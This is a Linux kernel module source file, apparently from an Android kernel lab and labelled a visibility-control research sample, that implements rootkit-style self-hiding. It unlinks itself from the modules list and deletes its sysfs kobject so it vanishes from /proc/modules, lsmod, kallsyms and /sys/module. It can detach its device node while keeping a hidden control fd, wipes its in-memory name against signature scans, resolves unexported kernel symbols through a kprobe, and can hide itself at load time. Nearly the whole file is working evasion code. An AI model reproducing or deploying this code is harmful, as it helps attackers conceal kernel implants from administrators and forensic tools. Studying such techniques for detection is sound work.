// SPDX-License-Identifier: GPL-2.0
/*
 * modhide.c - 可加载内核模块的可见性控制研究样本（v2）
 *
 * 覆盖的枚举通道：
 *   /proc/modules    <- modules 链表（list_head 摘除，seq_file 不再遍历到）
 *   /sys/module/X    <- module kobject（kobject_del 移除 sysfs 目录与 kset 成员）
 *   /proc/kallsyms   <- kallsyms 的模块符号遍历同样走 modules 链表，随之消失
 *   lsmod            <- /proc/modules 的格式化包装
 *   /proc/misc、/sys/class/misc/X、/dev/X（v2，MODHIDE_F_DETACH_DEV 时）
 *                    <- misc_deregister 摘走 misc 设备；hide 前打开的 fd 因
 *                       file->f_op 与 .owner 在 open 时绑定而继续可用
 *
 * v2 变更：
 *   1. modules 链表的摘除/插回移入 module_mutex 临界区（与 /proc/modules
 *      读方 m_start() 及 load_module/delete_module 的写方互斥）。ioctl 路径
 *      自行取锁；hide_on_load / exit 兜底路径运行在 load_module /
 *      delete_module 已持锁的回调里，必须走"已持锁"变体，再锁会自锁。
 *   2. 新增 MODHIDE_F_DETACH_DEV：hide 时 misc_deregister 摘走设备节点
 *      三通道；show 时 misc_register 恢复。控制通道 = hide 前打开的 fd。
 *   3. mh_kptr 内核地址粗筛按架构条件化（arm64 / x86_64 / riscv64 / arm32）。
 *
 * 设计约束（这几条决定了跨内核版本的可用性）：
 *   1. 不调用 kallsyms_lookup_name()：5.7 起未导出，GKI 上拿不到；
 *   2. 不引用 static 符号 module_kset：CONFIG_KALLSYMS_ALL=n 时它不在 kallsyms 里；
 *   3. 布局先按目标内核头编译期绑定，再用双向链表自校验确认偏移正确；
 *      /proc/modules 侧校验不过时退化为结构内扫描，kobject 侧校验不过直接
 *      返回 -ENOENT（宁可不隐藏，也不误删链上别人的节点）。
 *
 * 已知边界（见 REPORT.md 的通道矩阵）：/proc/vmallocinfo、dmesg、
 * find_module 内核内按名查找与内核内存扫描不在本文件处理范围内。
 */

#include <linux/capability.h>
#include <linux/fs.h>
#include <linux/init.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/kprobes.h>
#include <linux/list.h>
#include <linux/miscdevice.h>
#include <linux/module.h>
#include <linux/mutex.h>
#include <linux/string.h>
#include <linux/uaccess.h>
#include <linux/version.h>

#include "modhide.h"

#define MH_TAG "modhide: "

struct mh_state {
	struct mutex lock;
	bool hidden;
	bool name_scrubbed;
	bool dev_detached;	/* misc 设备已被 misc_deregister 摘走 */
	u64 list_node;		/* 本模块 list_head 的地址 */
	u64 list_prev;		/* 摘除前的两个邻居，恢复时校验 */
	u64 list_next;
	u64 kobj;		/* 本模块 kobject 的地址 */
	u64 kobj_parent;	/* kobject_del 会清空 kobj->parent，先存一份 */
	char name_copy[MODULE_NAME_LEN];
};

static struct mh_state mh = {
	.lock = __MUTEX_INITIALIZER(mh.lock),
};

static bool mh_hide_on_load;
module_param_named(hide_on_load, mh_hide_on_load, bool, 0400);
MODULE_PARM_DESC(hide_on_load,
		 "Hide the module right after init; the device node stays usable");

/*
 * detach_on_load=1 时加载即隐藏且摘走设备节点——此时控制口只剩"加载前
 * 打开的 fd"，而 insmod 流程里不存在这样的 fd。因此 init 路径实际忽略
 * 本参数并打警告（见 modhide_init）；它存在的意义是把"不能这么配"变成
 * 显式的、有日志的拒绝，而不是静默吞掉。
 */
static bool mh_detach_on_load;
module_param_named(detach_on_load, mh_detach_on_load, bool, 0400);
MODULE_PARM_DESC(detach_on_load,
		 "Request device detach on load; refused in init (no control fd yet)");

/* 内核地址空间粗筛，仅用于自校验的第一道过滤，按架构条件化。 */
static inline bool mh_kptr(u64 p)
{
#if defined(CONFIG_ARM64)
	return p >= 0xffff000000000000ULL;	/* arm64 内核空间下界 */
#elif defined(CONFIG_X86_64)
	return p >= 0xffff800000000000ULL;	/* x86_64 __START_KERNEL_map */
#elif defined(CONFIG_RISCV) && defined(CONFIG_64BIT)
	return p >= 0xffffffc000000000ULL;	/* riscv64 sv39/sv48 */
#else
	return p >= 0xc0000000UL;		/* arm32 / 其它 32 位 */
#endif
}

/*
 * module_mutex：kernel/module/main.c 里的全局对象（DEFINE_MUTEX），但**没有**
 * EXPORT_SYMBOL。out-of-tree 模块直接写 &module_mutex 编译期就是
 * undeclared identifier；强行 extern 引用则 modpost 报 undefined、
 * insmod 报 unknown symbol(-2)。所以运行时解析：
 *   register_kprobe("kallsyms_lookup_name") 取地址（该函数 5.7 起未导出，
 *   但符号仍在 kallsyms 表里）→ 调用它查 "module_mutex"。
 * 需要 CONFIG_KALLSYMS_ALL=y（GKI 5.10/6.1 默认开启）；解析失败时依赖该
 * 锁的路径返回 -ENOENT —— 宁可不隐藏，也不无锁改链表。
 */
static struct mutex *mh_mod_mutex;

static int mh_resolve_module_mutex(void)
{
	struct kprobe kp;
	unsigned long (*lookup)(const char *name) = NULL;
	unsigned long addr;

	memset(&kp, 0, sizeof(kp));
	kp.symbol_name = "kallsyms_lookup_name";
	if (register_kprobe(&kp))
		return -ENOENT;
	lookup = (unsigned long (*)(const char *))kp.addr;
	unregister_kprobe(&kp);
	if (!lookup)
		return -ENOENT;

	addr = lookup("module_mutex");
	if (!addr)
		return -ENOENT;
	mh_mod_mutex = (struct mutex *)addr;
	return 0;
}

/* 设备对象定义在文件末尾；hide/show 里的 detach/restore 先用前向声明。 */
static struct miscdevice mh_device;

/* ------------------------------------------------------------------ */
/* modules 链表：定位 list_head 成员                                    */
/* ------------------------------------------------------------------ */

/* 编译期偏移自校验：前后邻居必须互指回本节点，否则说明布局假设不成立。 */
static int mh_probe_list(struct module *mod, u64 *out)
{
	struct list_head *lh = &mod->list;
	struct list_head *next = lh->next;
	struct list_head *prev = lh->prev;

	if (!mh_kptr((u64)next) || !mh_kptr((u64)prev))
		return -ENOENT;
	if (next->prev != lh || prev->next != lh)
		return -ENOENT;
	*out = (u64)lh;
	return 0;
}

/*
 * 兜底扫描：只读 struct module 自身占用的内存，以及链表节点指向的
 * 地址（modules 头或其它模块的 list_head），不 deref 结构里其它指针。
 */
static int mh_scan_list(struct module *mod, u64 *out)
{
	u64 base = (u64)mod;
	u64 off;

	for (off = 0; off + sizeof(struct list_head) <= sizeof(struct module);
	     off += sizeof(void *)) {
		struct list_head *lh = (struct list_head *)(base + off);
		struct list_head *next = lh->next;
		struct list_head *prev = lh->prev;
		struct list_head *cur;
		int steps = 0;

		if (!mh_kptr((u64)next) || !mh_kptr((u64)prev))
			continue;
		if (next->prev != lh || prev->next != lh)
			continue;
		/* 沿 next 走几步，节点必须仍落在内核地址空间。 */
		for (cur = next; cur != lh && steps < 8; steps++) {
			if (!mh_kptr((u64)cur->next))
				break;
			cur = cur->next;
		}
		if (steps == 8)
			continue;
		*out = (u64)lh;
		return 0;
	}
	return -ENOENT;
}

static int mh_resolve_list(struct module *mod, u64 *out)
{
	int ret = mh_probe_list(mod, out);

	if (!ret)
		return 0;
	return mh_scan_list(mod, out);
}

/* ------------------------------------------------------------------ */
/* sysfs：定位 module kobject                                          */
/* ------------------------------------------------------------------ */

/*
 * module kobject 的判定条件：
 *   kobj->name        == mod->name
 *   kobj->kset->kobj.name == "module"    （module_kset 由 kset_create_and_add("module", ...) 创建）
 * 两个条件同时成立才认为偏移正确；不做结构扫描，避免把任意字段误当 kobject。
 */
static int mh_probe_kobj(struct module *mod, u64 *out, u64 *parent_out)
{
	struct kobject *k = &mod->mkobj.kobj;
	struct kset *kset = k->kset;
	const char *setname;

	if (!mh_kptr((u64)k->name) || !mh_kptr((u64)kset))
		return -ENOENT;
	if (!mh_kptr((u64)k->parent))
		return -ENOENT;
	if (strcmp(k->name, mod->name))
		return -ENOENT;
	if (!mh_kptr((u64)kset->kobj.name))
		return -ENOENT;
	setname = kset->kobj.name;
	if (strncmp(setname, "module", 6))
		return -ENOENT;

	*out = (u64)k;
	*parent_out = (u64)k->parent;
	return 0;
}

static int mh_resolve_kobj(struct module *mod, u64 *out, u64 *parent_out)
{
	return mh_probe_kobj(mod, out, parent_out);
}

/* ------------------------------------------------------------------ */
/* 隐藏 / 恢复                                                         */
/* ------------------------------------------------------------------ */

static void mh_unlink_list(u64 node)
{
	struct list_head *lh = (struct list_head *)node;
	struct list_head *prev = lh->prev;
	struct list_head *next = lh->next;

	mh.list_prev = (u64)prev;
	mh.list_next = (u64)next;
	next->prev = prev;
	prev->next = next;
	lh->next = lh;
	lh->prev = lh;
}

static int mh_relink_list(void)
{
	struct list_head *lh = (struct list_head *)mh.list_node;
	struct list_head *prev = (struct list_head *)mh.list_prev;
	struct list_head *next = (struct list_head *)mh.list_next;

	/*
	 * 隐藏期间若有别的模块加载/卸载，原邻居关系已经变了；
	 * 这时插回去会破坏链表，直接拒绝并保留隐藏状态。
	 */
	if (prev->next != next || next->prev != prev)
		return -EAGAIN;

	lh->next = next;
	lh->prev = prev;
	next->prev = lh;
	prev->next = lh;
	return 0;
}

/*
 * 隐藏。have_module_mutex 语义：
 *   false — ioctl 路径：本函数自行取 module_mutex。modules 链表的写必须与
 *           /proc/modules 读方（m_start 持 module_mutex）及 load/unload 写方
 *           （同样持锁）互斥，否则链表可被并发撕裂。
 *   true  — hide_on_load / 内核回调路径：load_module 调 mod->init() 时已经
 *           持有 module_mutex，本函数绝不能再锁（自锁死锁）。
 *
 * 不变式：detach_dev 的 misc_deregister 位于唯一失败点（kobject_add / relink
 * 均无）之后，因此 __mh_hide 返回失败 ⇒ 设备未被摘除 ⇒ 调用方回滚时对
 * 已注册设备 misc_deregister 仍是合法的一次性操作。
 */
static int __mh_hide(bool scrub, bool detach_dev, bool have_module_mutex)
{
	u64 node = 0, kobj = 0, parent = 0;
	int ret;

	if (mh.hidden)
		return 0;

	ret = mh_resolve_list(THIS_MODULE, &node);
	if (ret) {
		pr_err(MH_TAG "modules list node not found (%d)\n", ret);
		return ret;
	}

	ret = mh_resolve_kobj(THIS_MODULE, &kobj, &parent);
	if (ret) {
		pr_err(MH_TAG "module kobject not found (%d); refusing to unlink\n",
		       ret);
		return ret;
	}

	mh.list_node = node;
	mh.kobj = kobj;
	mh.kobj_parent = parent;
	mh.name_scrubbed = false;
	mh.dev_detached = false;

	if (!have_module_mutex) {
		if (!mh_mod_mutex)
			return -ENOENT;
		mutex_lock(mh_mod_mutex);
	}

	/* sysfs 侧先摘：kobject_del() 内部会清空 kobj->parent 并对 parent 落引用。 */
	kobject_del((struct kobject *)kobj);

	/* 再摘 modules 链表。 */
	mh_unlink_list(node);

	if (!have_module_mutex)
		mutex_unlock(mh_mod_mutex);

	/*
	 * misc 设备摘除与 modules 链表无锁交互（misc_list 走 misc_mtx，
	 * misc_deregister 内部自取），放临界区外。已打开的 fd 不受影响：
	 * file->f_op 与 .owner 模块引用在 open 时绑定，设备节点消失后
	 * ioctl 依旧路由到本模块。
	 */
	if (detach_dev) {
		misc_deregister(&mh_device);
		mh.dev_detached = true;
	}

	/* 可选：抹掉 struct module 内联名字，降低内存特征命中率。
	 * kobject 的 name 是独立分配，不受影响，恢复时先写回再 kobject_add。 */
	if (scrub) {
		strscpy(mh.name_copy, THIS_MODULE->name, sizeof(mh.name_copy));
		memset(THIS_MODULE->name, 0, MODULE_NAME_LEN);
		mh.name_scrubbed = true;
	}

	mh.hidden = true;
	pr_debug(MH_TAG "hidden list=%px kobj=%px scrub=%d dev_detached=%d\n",
		 (void *)node, (void *)kobj, scrub, mh.dev_detached);
	return 0;
}

static int __mh_show(bool have_module_mutex)
{
	int ret;

	if (!mh.hidden)
		return 0;

	if (mh.name_scrubbed) {
		strscpy(THIS_MODULE->name, mh.name_copy, MODULE_NAME_LEN);
		mh.name_scrubbed = false;
	}

	if (!have_module_mutex) {
		if (!mh_mod_mutex)
			return -ENOENT;
		mutex_lock(mh_mod_mutex);
	}

	ret = kobject_add((struct kobject *)mh.kobj,
			  (struct kobject *)mh.kobj_parent, NULL);
	if (ret && ret != -EEXIST)
		goto out_unlock;

	ret = mh_relink_list();
out_unlock:
	if (!have_module_mutex)
		mutex_unlock(mh_mod_mutex);

	if (ret) {
		/*
		 * kobject 已恢复但链表插回失败时是安全半态：sysfs 可见 +
		 * modules 链表隐藏。再次 show 时 kobject_add 返回 -EEXIST
		 *（被容忍），只重试链表。设备此时不能重建——设备回来而
		 * 模块仍隐藏，会让用户误判 show 已成功。
		 */
		return ret;
	}

	/* 链表恢复成功后才重建设备。misc_register 极低概率失败（minor 冲突）：
	 * 置位保留在 mh.dev_detached，STATUS 可见，pr_err 留痕；模块此时已
	 * visible，用户可重试 show（hidden 已清零的话走不到这里——所以把
	 * hidden 的清除放在本函数末尾，且 dev_detached 残留时 exit 路径会
	 * 跳过二次 deregister，见 modhide_exit）。 */
	if (mh.dev_detached) {
		if (misc_register(&mh_device)) {
			pr_err(MH_TAG "misc_register failed on show; device still detached\n");
		} else {
			mh.dev_detached = false;
		}
	}

	mh.hidden = false;
	return 0;
}

/* ------------------------------------------------------------------ */
/* 控制接口                                                            */
/* ------------------------------------------------------------------ */

static int mh_open(struct inode *inode, struct file *file)
{
	if (!capable(CAP_SYS_MODULE))
		return -EPERM;
	return 0;
}

static long mh_ioctl(struct file *file, unsigned int cmd, unsigned long arg)
{
	struct modhide_status st;
	struct modhide_opts op;
	long ret = 0;

	if (!capable(CAP_SYS_MODULE) && !capable(CAP_SYS_ADMIN))
		return -EPERM;

	if (mutex_lock_interruptible(&mh.lock))
		return -ERESTARTSYS;

	switch (cmd) {
	case MODHIDE_STATUS:
		memset(&st, 0, sizeof(st));
		st.version = MODHIDE_ABI_VERSION;
		st.hidden = mh.hidden;
		st.state = (__u32)THIS_MODULE->state;
		st.list_offset = mh.list_node ?
			(__u32)(mh.list_node - (u64)THIS_MODULE) : 0;
		st.kobj_offset = mh.kobj ?
			(__u32)(mh.kobj - (u64)THIS_MODULE) : 0;
		st.name_scrubbed = mh.name_scrubbed;
		st.dev_detached = mh.dev_detached;
		if (copy_to_user((void __user *)arg, &st, sizeof(st)))
			ret = -EFAULT;
		break;
	case MODHIDE_HIDE:
		if (copy_from_user(&op, (void __user *)arg, sizeof(op))) {
			ret = -EFAULT;
			break;
		}
		if (op.flags & ~MODHIDE_F_ALL) {
			ret = -EINVAL;
			break;
		}
		ret = __mh_hide(op.flags & MODHIDE_F_SCRUB_NAME,
				op.flags & MODHIDE_F_DETACH_DEV, false);
		break;
	case MODHIDE_SHOW:
		ret = __mh_show(false);
		break;
	default:
		ret = -ENOTTY;
	}

	mutex_unlock(&mh.lock);
	return ret;
}

static const struct file_operations mh_fops = {
	.owner = THIS_MODULE,
	.open = mh_open,
	.unlocked_ioctl = mh_ioctl,
#ifdef CONFIG_COMPAT
	.compat_ioctl = mh_ioctl,
#endif
	.llseek = no_llseek,
};

static struct miscdevice mh_device = {
	.minor = MISC_DYNAMIC_MINOR,
	.name = "modhide",
	.fops = &mh_fops,
	.mode = 0600,
};

static int __init modhide_init(void)
{
	int ret;

	ret = mh_resolve_module_mutex();
	if (ret)
		pr_warn(MH_TAG "module_mutex not resolvable (%d); ioctl hide/show refused, hide_on_load disabled\n",
			ret);

	ret = misc_register(&mh_device);
	if (ret) {
		pr_err(MH_TAG "misc_register failed: %d\n", ret);
		return ret;
	}

	if (mh_hide_on_load) {
		if (mh_detach_on_load)
			pr_warn(MH_TAG "detach_on_load ignored in init: no control fd exists before insmod returns; use hide ioctl with MODHIDE_F_DETACH_DEV instead\n");
		/* 无 module_mutex 指针时不隐藏：show ioctl 将永久失败，而隐藏
		 * 状态下按名字连 rmmod 都找不到本模块，等于把自己锁死。 */
		if (!mh_mod_mutex) {
			misc_deregister(&mh_device);
			return -ENOENT;
		}
		/* load_module 在持有 module_mutex 的状态下调 init 回调：
		 * 必须走"已持锁"变体。失败回滚里的 misc_deregister 合法，
		 * 因为 __mh_hide 的不变式保证失败 ⇒ 设备未被摘除。 */
		ret = __mh_hide(true, false, true);
		if (ret) {
			misc_deregister(&mh_device);
			return ret;
		}
	}
	return 0;
}

static void __exit modhide_exit(void)
{
	/*
	 * 隐藏状态下 rmmod 按名字找不到本模块，正常流程是用户态先 SHOW；
	 * 这里再兜一次，覆盖 "show 失败后仍被卸载" 的异常路径。
	 * delete_module 持有 module_mutex 调 exit 回调 ⇒ 已持锁变体。
	 */
	if (mh.hidden && !mh.dev_detached)
		__mh_show(true);
	/*
	 * dev_detached 时不允许再碰 misc_deregister：设备早已摘除，
	 * 二次 deregister 会对已脱链节点写坏内存（misc_list UAF）。
	 * 此刻链表自环节点随 struct module 释放而消失，kobject 已删，
	 * free_module 自身的 mod_sysfs_exit 会清理 sysfs 残留——全部安全。
	 */
	if (!mh.dev_detached)
		misc_deregister(&mh_device);
}

module_init(modhide_init);
module_exit(modhide_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Module visibility control sample for module enumeration channel analysis");
MODULE_AUTHOR("android-kernel lab");
